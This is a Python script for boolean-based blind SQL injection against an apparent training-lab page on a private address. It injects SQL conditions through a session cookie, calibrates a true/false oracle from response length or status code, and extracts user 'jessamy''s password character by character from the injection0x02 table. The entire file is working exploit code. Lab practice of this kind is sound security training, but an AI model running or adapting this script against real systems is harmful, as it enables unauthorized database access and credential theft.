import requests
import string
import sys

URL = "http://192.168.50.6/labs/i0x02.php"
SESSION = "6967cabefd763ac1a1a88e11159957db"
CHARSET = string.ascii_lowercase + string.digits
MAX_LEN = 32

def make_cookie(condition):
    """Build the session cookie with an arbitrary SQL condition appended."""
    payload = f"{SESSION}' and {condition}#"
    return {"session": payload}

def send(condition):
    """Send the request and return (status, length, snippet)."""
    cookies = make_cookie(condition)
    r = requests.get(URL, cookies=cookies)
    return r.status_code, len(r.text), r.text[:200]

def calibrate():
    """Probe known-true and known-false conditions to find the oracle."""
    print("[*] Calibrating oracle...\n")

    print("[>] Sending TRUE  condition:  1=1")
    t_status, t_len, t_snippet = send("1=1")
    print(f"    Status: {t_status}  |  Length: {t_len}")
    print(f"    Snippet: {t_snippet[:120]!r}\n")

    print("[>] Sending FALSE condition:  1=2")
    f_status, f_len, f_snippet = send("1=2")
    print(f"    Status: {f_status}  |  Length: {f_len}")
    print(f"    Snippet: {f_snippet[:120]!r}\n")

    if t_len == f_len and t_status == f_status:
        print("[!] No length or status difference detected.")
        print("[!] You may need a content-based oracle (search for a specific string).")
        sys.exit(1)

    if t_len != f_len:
        print(f"[+] Length differs: TRUE={t_len}  FALSE={f_len}")
        print(f"[+] Oracle: response length == {t_len} means TRUE\n")
        return ("length", t_len)

    if t_status != f_status:
        print(f"[+] Status differs: TRUE={t_status}  FALSE={f_status}")
        print(f"[+] Oracle: status == {t_status} means TRUE\n")
        return ("status", t_status)

def is_true(oracle, condition):
    """Test a SQL condition against the calibrated oracle."""
    mode, expected = oracle
    status, length, _ = send(condition)
    if mode == "length":
        return length == expected
    if mode == "status":
        return status == expected
    return False

def extract_password(oracle):
    print("[*] Starting extraction...\n")
    password = ""
    for pos in range(1, MAX_LEN + 1):
        found = False
        for ch in CHARSET:
            condition = (
                f"substring((select password from injection0x02 "
                f"where username = 'jessamy'), {pos}, 1) = '{ch}'"
            )
            if is_true(oracle, condition):
                password += ch
                print(f"[+] Position {pos:2}: {ch!r}  ->  {password}")
                found = True
                break
        if not found:
            print(f"\n[*] No match at position {pos} — likely end of string.")
            break
    return password

if __name__ == "__main__":
    oracle = calibrate()

    confirm = input("Proceed with extraction? [y/N]: ").strip().lower()
    if confirm != "y":
        print("[*] Aborted.")
        sys.exit(0)

    pw = extract_password(oracle)
    print(f"\n[+] Final password: {pw!r}")